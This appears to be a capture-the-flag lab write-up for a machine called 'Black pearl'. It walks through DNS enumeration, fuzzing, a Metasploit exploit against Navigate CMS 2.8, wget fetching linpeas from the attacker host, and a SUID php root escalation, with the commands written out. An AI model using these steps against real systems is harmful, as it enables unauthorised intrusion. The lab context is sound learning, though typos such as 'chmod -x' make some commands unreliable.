# Black pearl

![image.png](Black%20pearl/image.png)

![image.png](Black%20pearl/image%201.png)

![image.png](Black%20pearl/image%202.png)

![image.png](Black%20pearl/image%203.png)

```bash
dnsrecon -r 127.0.0.0/24 -n 192.168.137.135 -d blah
sudo nano /etc/hosts

```

![image.png](Black%20pearl/image%204.png)

After configuring the DNS close all of the browser tabs and search again after opening for http://blackpearl.tcm

![image.png](Black%20pearl/image%205.png)

Using ffuf again we found: [http://blackpearl.tcm/navigate/login.php](http://blackpearl.tcm/navigate/login.php) 

![image.png](Black%20pearl/image%206.png)

From the web page we have navigate cms 2.8 which is exploitable using metasploit

```bash
msfcosole
use exploit/multi/http/navigate_cms_rce
set rhost 192.168.137.135
set vhost blackpearl.tcm
run
```

Set the shell to look as standard with TTY shell. Easiest way is with python

```bash
which python
python -c 'import pty; pty.spawn("/bin/bash")'
python3 -m http.server 80
wget http://192.168.137.129/linpease.sh 
chmod -x linpease.sh
./linpease.sh
```

After running linpeas we can see from the information it gather that we have SUID capabilities. 

![image.png](Black%20pearl/image%207.png)

With this information we can look with gtobins ([https://gtfobins.github.io/gtfobins/php/#suid](https://gtfobins.github.io/gtfobins/php/#suid)) for php suid commands to take root.

![image.png](Black%20pearl/image%208.png)

Using the php7.3 path plus the suid marked path we got root access.

```bash
/tmp$ /usr/bin/php7.3 -r "pcntl_exec('/bin/sh', ['-p']);"
```